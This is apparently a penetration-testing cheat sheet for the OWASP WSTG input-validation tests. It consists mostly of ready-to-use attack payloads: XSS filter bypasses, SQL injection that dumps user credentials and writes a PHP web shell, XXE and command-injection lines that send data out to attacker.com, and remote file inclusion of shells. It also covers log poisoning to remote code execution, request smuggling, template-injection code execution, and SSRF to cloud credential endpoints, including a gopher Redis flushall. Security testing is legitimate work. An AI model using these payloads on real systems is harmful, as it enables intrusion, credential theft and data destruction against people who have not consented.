# Input Validation Testing — WSTG-INPV (01–19)

This is the largest and most critical testing category. It covers all injection vulnerabilities.

## Table of Contents
- [INPV-01: Reflected XSS](#inpv-01-reflected-xss)
- [INPV-02: Stored XSS](#inpv-02-stored-xss)
- [INPV-03: HTTP Verb Tampering](#inpv-03-http-verb-tampering)
- [INPV-04: HTTP Parameter Pollution](#inpv-04-http-parameter-pollution)
- [INPV-05: SQL Injection](#inpv-05-sql-injection)
- [INPV-06: LDAP Injection](#inpv-06-ldap-injection)
- [INPV-07: XML Injection / XXE](#inpv-07-xml-injection--xxe)
- [INPV-08: SSI Injection](#inpv-08-ssi-injection)
- [INPV-09: XPath Injection](#inpv-09-xpath-injection)
- [INPV-10: IMAP/SMTP Injection](#inpv-10-imapsmtp-injection)
- [INPV-11: Code Injection (LFI/RFI)](#inpv-11-code-injection-lfirfi)
- [INPV-12: Command Injection](#inpv-12-command-injection)
- [INPV-13: Format String Injection](#inpv-13-format-string-injection)
- [INPV-14: Incubated Vulnerabilities](#inpv-14-incubated-vulnerabilities)
- [INPV-15: HTTP Splitting/Smuggling](#inpv-15-http-splittingsmuggling)
- [INPV-16: HTTP Incoming Requests](#inpv-16-http-incoming-requests)
- [INPV-17: Host Header Injection](#inpv-17-host-header-injection)
- [INPV-18: SSTI](#inpv-18-ssti)
- [INPV-19: SSRF](#inpv-19-ssrf)

---

## INPV-01: Reflected XSS

### Testing Approach
1. **Detect input vectors** — every parameter, header, path segment
2. **Inject test string** — unique identifiable string (e.g., `aaaaaa<>'"`)
3. **Analyze reflection** — where/how is input reflected? What encoding/filtering?
4. **Craft payload** — based on reflection context

### Context-Specific Payloads

**HTML body context:**
```html
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<body onload=alert(1)>
<details open ontoggle=alert(1)>
<marquee onstart=alert(1)>
```

**HTML attribute context:**
```html
" onfocus=alert(1) autofocus="
" onmouseover=alert(1) "
'><script>alert(1)</script>
```

**JavaScript context:**
```javascript
';alert(1);//
\';alert(1);//
</script><script>alert(1)</script>
```

**URL context:**
```
javascript:alert(1)
data:text/html,<script>alert(1)</script>
```

### Filter Bypass Techniques
```html
<ScRiPt>alert(1)</ScRiPt>                    <!-- case variation -->
<scr<script>ipt>alert(1)</scr</script>ipt>   <!-- nested tags -->
<img src=x onerror="&#97;&#108;&#101;&#114;&#116;&#40;&#49;&#41;">  <!-- HTML entities -->
<img src=x onerror=alert`1`>                  <!-- template literals -->
<svg/onload=alert(1)>                         <!-- no space needed -->
%3Cscript%3Ealert(1)%3C/script%3E             <!-- URL encoding -->
%253Cscript%253Ealert(1)%253C/script%253E     <!-- double URL encoding -->
<img src=x onerror=alert(String.fromCharCode(88,83,83))>  <!-- CharCode -->
```

### Tools
- dalfox, XSStrike, Burp Scanner, OWASP ZAP active scan

---

## INPV-02: Stored XSS

### Injection Points
- User profiles (name, bio, avatar URL)
- Comments, forum posts, reviews
- File names (uploaded file metadata)
- Email subject/body fields
- Chat messages
- Error logs (log injection → stored XSS in admin panel)
- HTTP headers (User-Agent stored in logs)
- File upload (SVG with embedded JS, HTML files)

### SVG XSS Payload
```xml
<?xml version="1.0" standalone="no"?>
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)">
</svg>
```

---

## INPV-03: HTTP Verb Tampering

### Override Headers
```
X-HTTP-Method-Override: PUT
X-HTTP-Method: DELETE
X-Method-Override: PATCH
_method=PUT (POST parameter)
```

---

## INPV-04: HTTP Parameter Pollution

### Test
Send duplicate parameters and observe which value the server uses:
```
GET /search?q=legitimate&q=malicious
POST body: q=legitimate&q=malicious
```

### Backend Behavior Varies
| Technology | Parameter Used |
|------------|----------------|
| ASP.NET/IIS | All (concatenated with comma) |
| PHP/Apache | Last occurrence |
| JSP/Tomcat | First occurrence |
| Python/Django | Last occurrence |
| Ruby/Rails | Last occurrence |
| Node.js/Express | First (or array) |

---

## INPV-05: SQL Injection

### Detection Payloads
```sql
'                          -- single quote error
''                         -- escaped quote (no error = potential SQLi)
' OR '1'='1                -- always-true condition
' OR '1'='2                -- always-false condition
' AND 1=1--                -- true condition
' AND 1=2--                -- false condition (compare responses)
1 OR 1=1                   -- numeric injection
1' ORDER BY 1--            -- column count enumeration
1' UNION SELECT NULL--     -- UNION test
'; WAITFOR DELAY '0:0:5'-- -- time-based (SQL Server)
' AND SLEEP(5)--           -- time-based (MySQL)
' AND pg_sleep(5)--        -- time-based (PostgreSQL)
1' AND (SELECT 1 FROM (SELECT(SLEEP(5)))a)-- -- blind MySQL
```

### UNION-Based SQLi
```sql
' UNION SELECT 1,2,3--                    -- find column count
' UNION SELECT NULL,NULL,NULL--
' UNION SELECT username,password,3 FROM users--
' UNION SELECT table_name,NULL,NULL FROM information_schema.tables--
' UNION SELECT column_name,NULL,NULL FROM information_schema.columns WHERE table_name='users'--
```

### Database-Specific Techniques

**MySQL:**
```sql
' UNION SELECT @@version,NULL--
' UNION SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database()--
' UNION SELECT GROUP_CONCAT(column_name) FROM information_schema.columns WHERE table_name='users'--
' UNION SELECT LOAD_FILE('/etc/passwd'),NULL--    -- file read
' UNION SELECT 1,'<?php system($_GET["c"]);?>' INTO OUTFILE '/var/www/shell.php'--  -- file write
```

**SQL Server (MSSQL):**
```sql
'; EXEC xp_cmdshell('whoami')--              -- command execution
'; EXEC sp_makewebtask '/var/www/out.html','SELECT * FROM users'--
' UNION SELECT name,NULL FROM sysdatabases--
' UNION SELECT name,NULL FROM sysobjects WHERE xtype='U'--
```

**PostgreSQL:**
```sql
'; SELECT pg_ls_dir('/')--
' UNION SELECT version(),NULL--
'; COPY (SELECT '') TO PROGRAM 'id'--        -- command execution
' UNION SELECT table_name,NULL FROM information_schema.tables--
```

**Oracle:**
```sql
' UNION SELECT banner,NULL FROM v$version--
' UNION SELECT table_name,NULL FROM all_tables--
' UNION SELECT column_name,NULL FROM all_tab_columns WHERE table_name='USERS'--
' UNION SELECT UTL_HTTP.REQUEST('http://attacker.com/'||password) FROM users--
```

**NoSQL (MongoDB):**
```javascript
{"username": {"$ne": ""}, "password": {"$ne": ""}}
{"username": {"$gt": ""}, "password": {"$gt": ""}}
{"username": {"$regex": "^admin"}, "password": {"$ne": ""}}
```

### Tools
```bash
sqlmap -u "https://target.com/page?id=1" --dbs
sqlmap -u "https://target.com/page?id=1" -D dbname --tables
sqlmap -u "https://target.com/page?id=1" -D dbname -T users --dump
sqlmap -r request.txt --level=5 --risk=3
```

---

## INPV-06: LDAP Injection

### Payloads
```
*)(uid=*))(|(uid=*
*)(objectClass=*))
admin)(|(password=*))
```

### Test Methodology
- Inject in login fields that query LDAP
- Use wildcards `*` to extract data
- Test logical operators `|`, `&`, `!`

---

## INPV-07: XML Injection / XXE

### XXE Payloads

**Basic file read:**
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root>&xxe;</root>
```

**SSRF via XXE:**
```xml
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">
]>
<root>&xxe;</root>
```

**Blind XXE (out-of-band):**
```xml
<!DOCTYPE foo [
  <!ENTITY % xxe SYSTEM "http://attacker.com/evil.dtd">
  %xxe;
]>
```
External DTD (evil.dtd):
```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://attacker.com/?data=%file;'>">
%eval;
%exfil;
```

**Billion Laughs DoS:**
```xml
<!DOCTYPE lolz [
  <!ENTITY lol "lol">
  <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
  <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
]>
<root>&lol3;</root>
```

### Where to Test
- XML/SOAP API endpoints
- File upload (DOCX, XLSX, SVG — all XML-based)
- RSS/Atom feeds
- SAML authentication

---

## INPV-08: SSI Injection

### Payloads
```
<!--#exec cmd="id"-->
<!--#exec cmd="cat /etc/passwd"-->
<!--#echo var="DOCUMENT_NAME"-->
<!--#echo var="DATE_LOCAL"-->
<!--#include virtual="/etc/passwd"-->
```
Test on pages with `.shtml`, `.shtm`, `.stm` extensions.

---

## INPV-09: XPath Injection

### Payloads
```
' or '1'='1
' or ''='
x' or name()='username' or 'x'='y
1 and count(/*)=1
1 and string-length(name(/*[1]))=4
```

---

## INPV-10: IMAP/SMTP Injection

### SMTP Header Injection
```
victim@example.com%0aCc:attacker@evil.com
victim@example.com%0d%0aBcc:attacker@evil.com
```

### IMAP Injection
```
CRLF injection in IMAP commands to manipulate mailbox operations
```

---

## INPV-11: Code Injection (LFI/RFI)

### Local File Inclusion (LFI)
```
?page=../../../etc/passwd
?page=....//....//....//etc/passwd
?page=php://filter/convert.base64-encode/resource=config.php
?page=php://input  (POST body: <?php system('id'); ?>)
?page=data://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpOyA/Pg==
?page=/var/log/apache2/access.log  (log poisoning)
?page=/proc/self/environ
```

### PHP Wrappers
```
php://filter/convert.base64-encode/resource=index.php
php://input
php://data
expect://id
zip://shell.zip#shell.php
phar://shell.phar/shell.php
```

### Remote File Inclusion (RFI)
```
?page=http://attacker.com/shell.txt
?page=http://attacker.com/shell.txt%00
?page=\\attacker.com\share\shell.php
```

### Log Poisoning for LFI-to-RCE
1. Inject PHP code into User-Agent: `<?php system($_GET['c']); ?>`
2. Include the log file: `?page=/var/log/apache2/access.log&c=id`

---

## INPV-12: Command Injection

### Payloads
```bash
; id
| id
|| id
& id
&& id
`id`
$(id)
%0aid                          # newline
;{id}                          # brace expansion
id | base64                    # pipe output
; curl http://attacker.com/$(whoami)  # out-of-band
```

### Blind Command Injection
```bash
; sleep 5                      # time-based
; ping -c 5 attacker.com      # out-of-band DNS
; curl http://attacker.com    # out-of-band HTTP
; nslookup attacker.com       # DNS exfiltration
; wget http://attacker.com/$(cat /etc/hostname)
```

### Filter Bypass
```bash
;l$()s                         # empty substitution
;l''s                          # empty quotes
;l""s                          # empty double quotes
;/???/??t /???/p??s??          # glob patterns (/bin/cat /etc/passwd)
;cat${IFS}/etc/passwd          # IFS instead of space
;cat$IFS/etc/passwd
;{cat,/etc/passwd}             # brace expansion
```

### Tools
```bash
commix -u "https://target.com/page?ip=127.0.0.1" --level=3
```

---

## INPV-13: Format String Injection

### Payloads
```
%s%s%s%s%s
%x%x%x%x%x
%n%n%n%n%n   (write — dangerous, can crash)
%p%p%p%p%p
AAAA%08x.%08x.%08x.%08x
```
Primarily affects C/C++ applications, not typical web apps. Test in CGI binaries or native modules.

---

## INPV-14: Incubated Vulnerabilities

### Concept
Payloads stored now, triggered later — by different users or systems.
- XSS in log viewer (inject via User-Agent, trigger when admin views logs)
- SQL injection in batch processing (inject in form, triggered during nightly batch)
- Command injection in filename (uploaded file processed later by backend)

---

## INPV-15: HTTP Splitting/Smuggling

### HTTP Response Splitting (CRLF Injection)
```
%0d%0aContent-Type: text/html%0d%0a%0d%0a<script>alert(1)</script>
%0d%0aSet-Cookie: admin=true
%0d%0aLocation: http://evil.com
```

### HTTP Request Smuggling
**CL.TE (front-end uses Content-Length, back-end uses Transfer-Encoding):**
```
POST / HTTP/1.1
Host: target.com
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED
```

**TE.CL (front-end uses Transfer-Encoding, back-end uses Content-Length):**
```
POST / HTTP/1.1
Host: target.com
Content-Length: 3
Transfer-Encoding: chunked

8
SMUGGLED
0

```

### Tools
- Burp Suite smuggler extension, smuggler.py

---

## INPV-16: HTTP Incoming Requests

### Test
- Server-side parameter injection via headers
- `X-Forwarded-For` spoofing for IP-based ACLs
- `X-Original-URL` / `X-Rewrite-URL` for path-based ACL bypass

---

## INPV-17: Host Header Injection

### Payloads
```
Host: evil.com
Host: target.com
X-Forwarded-Host: evil.com

Host: target.com:@evil.com
Host: target.com#@evil.com
Host: evil.com%00target.com
```

### Attack Scenarios
- **Password reset poisoning:** Reset link uses Host header → link points to attacker domain
- **Cache poisoning:** Cache keyed on URL but not Host → serve malicious content
- **SSRF:** Backend uses Host header for internal routing

---

## INPV-18: SSTI (Server-Side Template Injection)

### Detection Payloads
```
{{7*7}}         → 49 (Jinja2, Twig, Django)
${7*7}          → 49 (Freemarker, Velocity, Thymeleaf)
<%= 7*7 %>      → 49 (ERB/Ruby)
#{7*7}          → 49 (Pug/Jade)
{{7*'7'}}       → 7777777 (Jinja2 — confirms template engine)
```

### Exploitation by Engine

**Jinja2 (Python):**
```python
{{ config.items() }}
{{ ''.__class__.__mro__[1].__subclasses__() }}
{{ ''.__class__.__mro__[1].__subclasses__()[<index>]('id',shell=True,stdout=-1).communicate() }}
```

**Twig (PHP):**
```php
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
```

**Freemarker (Java):**
```java
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
${"freemarker.template.utility.Execute"?new()("id")}
```

**ERB (Ruby):**
```ruby
<%= system("id") %>
<%= `id` %>
```

### Tools
- tplmap (automated SSTI exploitation)
```bash
tplmap -u "https://target.com/page?name=test"
```

---

## INPV-19: SSRF (Server-Side Request Forgery)

### Basic Payloads
```
http://127.0.0.1
http://localhost
http://0.0.0.0
http://[::1]
http://0177.0.0.1           (octal)
http://2130706433            (decimal)
http://0x7f000001            (hex)
http://127.1                 (shorthand)
http://127.0.0.1:22          (port scan)
http://127.0.0.1:6379        (Redis)
http://127.0.0.1:27017       (MongoDB)
```

### Cloud Metadata Endpoints
```
# AWS
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://169.254.169.254/latest/user-data/

# GCP
http://metadata.google.internal/computeMetadata/v1/  (requires header: Metadata-Flavor: Google)

# Azure
http://169.254.169.254/metadata/instance?api-version=2021-02-01  (requires header: Metadata: true)

# DigitalOcean
http://169.254.169.254/metadata/v1/
```

### Bypass Filters
```
http://127.0.0.1 → http://0x7f.0x00.0x00.0x01
http://127.0.0.1 → http://2130706433
http://127.0.0.1 → http://017700000001
http://127.0.0.1 → http://127.1
http://127.0.0.1 → http://0
http://evil.com → DNS rebinding (resolve to internal IP)
http://localhost → http://localtest.me (resolves to 127.0.0.1)
URL with auth: http://expected.com@evil.com
URL with fragment: http://evil.com#@expected.com
```

### Protocol Smuggling
```
gopher://127.0.0.1:6379/_*1%0d%0a$8%0d%0aflushall%0d%0a  (Redis via gopher)
dict://127.0.0.1:6379/info
file:///etc/passwd
```

### Tools
- SSRFmap, Gopherus (gopher payload generator)
